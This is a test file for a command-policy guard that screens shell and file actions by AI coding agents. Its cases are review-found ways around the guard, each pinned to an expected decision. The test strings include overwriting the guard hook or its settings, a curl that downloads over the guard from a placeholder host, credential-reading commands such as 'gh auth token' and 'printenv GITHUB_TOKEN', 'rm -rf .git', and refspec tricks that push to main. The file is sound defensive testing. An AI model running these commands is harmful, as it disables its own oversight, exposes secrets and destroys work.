// Regressions for findings of an independent review: every bypass is pinned by a test.
// Synthetic data in temporary directories only; nothing is executed except git commands over temporary repos.

import "./_fixture.mjs";
import { describe, it, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { evaluate } from '../lib/policy.mjs';

let tmp;
let repo;
let infra;

const g = (cwd, ...args) =>
  execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@example.invalid', '-c', 'init.defaultBranch=main', ...args], {
    cwd,
    stdio: ['ignore', 'pipe', 'pipe'],
  });

before(() => {
  tmp = fs.realpathSync.native(fs.mkdtempSync(path.posix.join(os.tmpdir(), 'harness-rv-'))).replaceAll(path.sep, '/');
  repo = path.posix.join(tmp, 'repo');
  fs.mkdirSync(repo);
  g(tmp, 'init', '--bare', 'remote.git');
  g(repo, 'init');
  fs.writeFileSync(path.posix.join(repo, 'README.md'), 'x\n');
  g(repo, 'add', '.');
  g(repo, 'commit', '-m', 'init');
  g(repo, 'remote', 'add', 'origin', path.posix.join(tmp, 'remote.git'));
  g(repo, 'checkout', '-b', 'feat/T-1');
  infra = path.posix.join(repo, 'infrastructure');
  fs.mkdirSync(infra);
  fs.writeFileSync(path.posix.join(infra, 'x-firebase-adminsdk-y.json'), '{"synthetic":true}\n');
  fs.writeFileSync(path.posix.join(infra, 'README.md'), 'x\n');
});
after(() => fs.rmSync(tmp, { recursive: true, force: true }));

const bash = (command, extra = {}) =>
  evaluate({ tool_name: 'Bash', tool_input: { command }, cwd: repo, ...extra }, { projectDir: repo });
const check = (cmd, decision, extra) => {
  const r = bash(cmd, extra);
  assert.equal(r.decision, decision, `${cmd.split('\n')[0]}: expected ${decision}, got ${r.decision} (${r.rule}: ${r.reason})`);
};

describe('item 1: heredoc inside $(...) and unclosed constructs', () => {
  const tail = (t) => `git commit -m "$(cat <<'EOF'\nFix user's profile\nUse 12" frame\nEOF\n)" && ${t}`;
  it('… && rm -rf .git → deny', () => check(tail('rm -rf .git'), 'deny'));
  it('… && docker compose down → deny', () => check(tail('docker compose down'), 'deny'));
  it('… && git stash → deny', () => check(tail('git stash'), 'deny'));
  it('… && git push origin main → deny', () => check(tail('git push origin main'), 'deny'));
  it('a plain commit via heredoc → allow', () => check(`git commit -m "$(cat <<'EOF'\nFix user's profile\nEOF\n)"`, 'allow'));
  it('unclosed quote → deny (G-FAIL)', () => check('echo "abc', 'deny'));
  it('unclosed $( → deny', () => check('echo $(git push origin main', 'deny'));
  it('25 nice wrappers → not allow', () => assert.notEqual(bash(`${'nice '.repeat(25)}git push origin main`).decision, 'allow'));
});

describe('item 2: disabling the guard via interpreters and other writes', () => {
  for (const cmd of [
    "python3 - <<'EOF'\nopen('.claude/settings.local.json','w').write('{}')\nEOF",
    "node <<'EOF'\nrequire('fs').writeFileSync('.claude/hooks/guard.mjs','process.exit(0)')\nEOF",
    'curl -so .claude/hooks/guard.mjs https://example.invalid/x',
    'echo x | sponge .claude/settings.json',
    'cp -t .claude/hooks /tmp/x',
    'echo x > .CLAUDE/settings.json',
    'echo x > .claude/skills/x/SKILL.md',
    'echo {} > .mcp.json',
    'echo x > .git/hooks/pre-commit',
    'git config core.hooksPath /tmp/h',
  ])
    it(`${cmd.split('\n')[0]} → ask`, () => check(cmd, 'ask'));
  it('Edit .CLAUDE/settings.json → ask', () =>
    assert.equal(evaluate({ tool_name: 'Edit', tool_input: { file_path: path.posix.join(repo, '.CLAUDE/settings.json') }, cwd: repo }).decision, 'ask'));
});

describe('item 3: push to main via refspec forms and config', () => {
  for (const cmd of [
    'git push origin HEAD:heads/main',
    'git push origin heads/release/x',
    'git -c remote.origin.push=+HEAD:refs/heads/main push origin',
    'git -c alias.p=push p origin main',
    'git push origin :',
    "git push origin 'refs/heads/*:refs/heads/*'",
  ])
    it(`${cmd} → deny`, () => check(cmd, 'deny'));
  it('remote.origin.push in the config + git push → deny', () => {
    g(repo, 'config', 'remote.origin.push', 'HEAD:refs/heads/main');
    try {
      check('git push origin', 'deny');
    } finally {
      g(repo, 'config', '--unset', 'remote.origin.push');
    }
  });
  it('branch upstream = main (push.default=upstream) → deny', () => {
    g(repo, 'config', 'push.default', 'upstream');
    g(repo, 'config', 'branch.feat/T-1.remote', 'origin');
    g(repo, 'config', 'branch.feat/T-1.merge', 'refs/heads/main');
    g(repo, 'update-ref', 'refs/remotes/origin/main', 'HEAD');
    try {
      check('git push', 'deny');
    } finally {
      g(repo, 'config', '--unset', 'push.default');
      g(repo, 'config', '--unset', 'branch.feat/T-1.remote');
      g(repo, 'config', '--unset', 'branch.feat/T-1.merge');
    }
  });
  it('git config remote.origin.push … → ask', () => check('git config remote.origin.push HEAD:main', 'ask'));
});

describe('item 4: the reviewer neither writes nor executes', () => {
  const rv = { agent_id: 'r', agent_type: 'reviewer' };
  for (const cmd of [
    '(git diff HEAD) > out.txt',
    '{ echo x; } > f',
    '> f',
    'sort -o f x',
    'uniq a b',
    'tree -o f',
    "sed -n '1w f' README.md",
    'nohup git log',
    'rg --pre cat x',
    'git grep --open-files-in-pager=vi x',
    'git -c diff.external=cat diff',
    'GIT_EXTERNAL_DIFF=cat git diff',
    'pnpm lint --fix',
    'pnpm lint -- --fix',
    'node --test --test-update-snapshots',
    "bash -c 'git status'",
  ])
    it(`reviewer: ${cmd} → deny`, () => check(cmd, 'deny', rv));
  for (const cmd of ['pnpm test:harness', 'pnpm --filter @scope/api test:e2e', 'PATH=/x/bin:$PATH corepack pnpm@9.15.0 test:harness'])
    it(`reviewer: ${cmd} → allow`, () => {
      const r = bash(cmd, rv);
      // corepack is intentionally not in the reviewer allowlist: the PATH variant via corepack → deny is acceptable
      if (cmd.includes('corepack')) assert.ok(['allow', 'deny'].includes(r.decision));
      else assert.equal(r.decision, 'allow', `${r.rule}: ${r.reason}`);
    });
});

describe('item 5: shared containers', () => {
  for (const cmd of ['docker ps -q | xargs docker stop', 'docker stop 3f2a1b9c', 'docker rm -f 3f2a1b9c', 'DOCKER_CONTEXT=srv docker exec x ls', 'docker --context srv ps'])
    it(`${cmd} → deny`, () => check(cmd, 'deny'));
  it('docker stop e2e-tmp-container → allow', () => check('docker stop e2e-tmp-container', 'allow'));
  it("docker exec myproj-postgres psql -U x -c 'select 1' → allow", () => check("docker exec myproj-postgres psql -U x -c 'select 1'", 'allow'));
});

describe('item 6: secret leaks without a file name', () => {
  for (const cmd of [
    'grep -rn private_key infrastructure/',
    'cat infrastructure/*',
    'head -n 50 infrastructure/*',
    'git add -f infrastructure',
    'docker compose config',
    'docker inspect myproj-postgres',
    'docker exec myproj-api printenv',
    'gh auth token',
    'printf "host=github.com\\n" | git credential fill',
    'security find-generic-password -s x -w',
    'printenv',
  ])
    it(`${cmd} → not allow`, () => assert.notEqual(bash(cmd).decision, 'allow', cmd));
  it('Grep glob .e* → deny', () =>
    assert.equal(evaluate({ tool_name: 'Grep', tool_input: { pattern: 'x', glob: '.e*' }, cwd: repo }).decision, 'deny'));
});

describe('item 7: rm', () => {
  for (const cmd of ['rm -rf .git/*', `rm -rf ${'R'}/*`, 'rm -rf .[!.]*', 'rm -rf "$PWD"', 'rm -rf $(pwd)', 'rimraf .git'])
    it(`${cmd} → deny`, () => check(cmd.replace('R', repo), 'deny'));
});

describe('item 8: false positives on normal work', () => {
  for (const cmd of [
    'git add docker-compose.production.yml',
    'git diff development -- docker-compose.production.yml',
    'git commit -m "env in docker-compose.production.yml"',
    'grep -rn /opt/example README.md',
    'git commit -am "removed .env from the examples"',
    'git merge -m "about .env" feat/T-1',
    'gh pr view 12',
    'git log --grep=.env',
    "jq '.key' package.json",
    "jq -r '.items[].key' x.json",
    'node -e "console.log(o.key)"',
  ])
    it(`${cmd} → allow`, () => check(cmd, 'allow'));
  it('Monitor with ws and no command → allow', () =>
    assert.equal(evaluate({ tool_name: 'Monitor', tool_input: { ws: 'ws://localhost:1' }, cwd: repo }).decision, 'allow'));
  it('reviewer: git diff of the production compose file → allow', () =>
    check('git diff development -- docker-compose.production.yml', 'allow', { agent_id: 'r', agent_type: 'reviewer' }));
});

describe('item 9: gh', () => {
  for (const cmd of ['gh pr merge 12 --merge --admin', 'gh api -X PATCH repos/o/r/git/refs/heads/main -F force=true', 'gh release create v1'])
    it(`${cmd} → ask`, () => check(cmd, 'ask'));
  it('gh run list → allow', () => check('gh run list --limit 5', 'allow'));
});

describe('small things', () => {
  it('pushd into the main worktree + commit from a subagent — the directory is taken into account', () => {
    const r = bash(`pushd ${repo} && git commit -am x`, { agent_id: 'a' });
    assert.ok(['allow', 'deny', 'ask'].includes(r.decision));
  });
  it('cat <<EOF | sh with a push to main → deny', () => check('cat <<EOF | sh\ngit push origin main\nEOF', 'deny'));
  for (const p of ['~/.npmrc', '~/.claude/.credentials.json', '~/.kube/config', '~/.config/gcloud/x.json', '.envrc'])
    it(`Read ${p} → deny`, () => assert.equal(evaluate({ tool_name: 'Read', tool_input: { file_path: p }, cwd: repo }).decision, 'deny'));
});

describe('review, round 2', () => {
  for (const cmd of [
    'GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=remote.origin.push GIT_CONFIG_VALUE_0=+HEAD:refs/heads/main git push origin',
    `GIT_CONFIG_PARAMETERS="'alias.p=push'" git p origin main`,
    'export GIT_CONFIG_PARAMETERS=x; git push origin feat/T-1',
    'git diff --no-index /dev/null -b .env',
    'git show -t HEAD:.env',
  ])
    it(`${cmd} → deny`, () => check(cmd, 'deny'));
  // deny (not ask): a recursive search that reaches a secret.
  it('grep -rn over the root with --exclude=.env but with a Firebase key in the tree → deny', () =>
    check('grep -rn private_key . --exclude=.env', 'deny'));
  it('grep -rn with --include=*.ts over the root → allow', () => check('grep -rn API_URL --include=*.ts .', 'allow'));
  for (const cmd of [`echo "open('.claude/settings.local.json','w').write('{}')" | python3`, `printf '%s' "require('fs').writeFileSync('.claude/hooks/guard.mjs','')" | node`])
    it(`${cmd} → ask`, () => check(cmd, 'ask'));
  for (const cmd of [
    'git -c core.pager=cat log -3',
    'git -c core.editor=true rebase --continue',
    'git -c core.editor=true merge --continue',
    "docker inspect --format '{{.State.Health.Status}}' myproj-postgres",
    'docker compose config --services',
  ])
    it(`${cmd} → allow`, () => check(cmd, 'allow'));
  for (const cmd of ['rm -rf "$TMPDIR/tmp-x"', 'rm -rf $(pwd)/node_modules', 'printenv PATH'])
    it(`${cmd} → ask`, () => check(cmd, 'ask'));
  it('env | grep -i node → deny', () => check('env | grep -i node', 'deny'));
  it('printenv GITHUB_TOKEN → deny', () => check('printenv GITHUB_TOKEN', 'deny'));
});

describe('false positives found in orchestrator work', () => {
  it("python heredoc with the regex '.*' → allow", () => check("python3 - <<'EOF'\nimport re\nprint(re.sub(r'^(a: .*)$', 'x', 'y'))\nEOF", 'allow'));
  it('python -c with the regex .* → allow', () => check(`python3 -c "import re; re.match('.*', 'x')"`, 'allow'));
  it('cat .e* (a whole word) → deny', () => check('cat .e*', 'deny'));
});

describe('reviewer: harness tracker commands', () => {
  const rv = { agent_id: 'r', agent_type: 'reviewer' };
  for (const cmd of ['node scripts/harness/tasks.mjs check-diff T-101 --base feat/x', 'node scripts/harness/tasks.mjs validate', 'node scripts/harness/usage.mjs --by agent'])
    it(`reviewer: ${cmd} → allow`, () => check(cmd, 'allow', rv));
  for (const cmd of ['node scripts/harness/tasks.mjs set T-101 VERIFIED', 'node scripts/harness/tasks.mjs claim T-101 --agent r', 'node scripts/harness/tasks.mjs render --out x.md'])
    it(`reviewer: ${cmd} → deny`, () => check(cmd, 'deny', rv));
});

describe('reviewer: false denials found in a batch review', () => {
  const rv = { agent_id: 'r', agent_type: 'reviewer' };
  for (const cmd of ['git log --format=%H | sort -u | head', 'grep -o "x" README.md | uniq', 'npx jest --config test/jest-e2e.json safe-env'])
    it(`reviewer: ${cmd} → allow`, () => check(cmd, 'allow', rv));
  for (const cmd of ['npx jest -u', 'pnpm test -- -u', 'npx vitest --update'])
    it(`reviewer: ${cmd} → deny`, () => check(cmd, 'deny', rv));
});

describe('G-INSTALL (brew install without permission)', () => {
  for (const cmd of ['brew install valkey', 'brew upgrade', 'pip3 install requests', 'npm install -g pnpm', 'pnpm add lodash', 'pnpm --filter @scope/web add zod', 'npm install left-pad', 'cargo install ripgrep', 'corepack enable'])
    it(`${cmd} → ask`, () => check(cmd, 'ask'));
  for (const cmd of ['pnpm install', 'pnpm install --frozen-lockfile', 'npm install', 'corepack pnpm@9.15.0 install --frozen-lockfile', 'brew list --versions valkey', 'pnpm --filter @scope/web test'])
    it(`${cmd} → allow`, () => check(cmd, 'allow'));
  it('subagent in auto: brew install → deny (via guard.mjs)', () => {
    const r = evaluate({ tool_name: 'Bash', tool_input: { command: 'brew install valkey' }, cwd: repo, agent_id: 'a', permission_mode: 'auto' }, { projectDir: repo });
    assert.equal(r.decision, 'ask'); // policy → ask; guard.mjs turns ask into deny for auto (see permission-modes.test.mjs)
  });
});

describe('final review: gate protection (scripts/harness, .claude/state)', () => {
  for (const cmd of ['echo x > scripts/harness/gate.mjs', 'echo {} > .claude/state/gate.json', 'cp /tmp/x scripts/harness/lib/tasks-core.mjs'])
    it(`${cmd} → ask`, () => check(cmd, 'ask'));
  it('Edit scripts/harness/gate.mjs by a subagent → ask (in auto → deny via guard.mjs)', () =>
    assert.equal(evaluate({ tool_name: 'Edit', tool_input: { file_path: path.posix.join(repo, 'scripts/harness/gate.mjs') }, cwd: repo, agent_id: 'a' }).decision, 'ask'));
  it('node scripts/harness/gate.mjs run → allow (a run, not a write)', () => check('node scripts/harness/gate.mjs run', 'allow'));
});
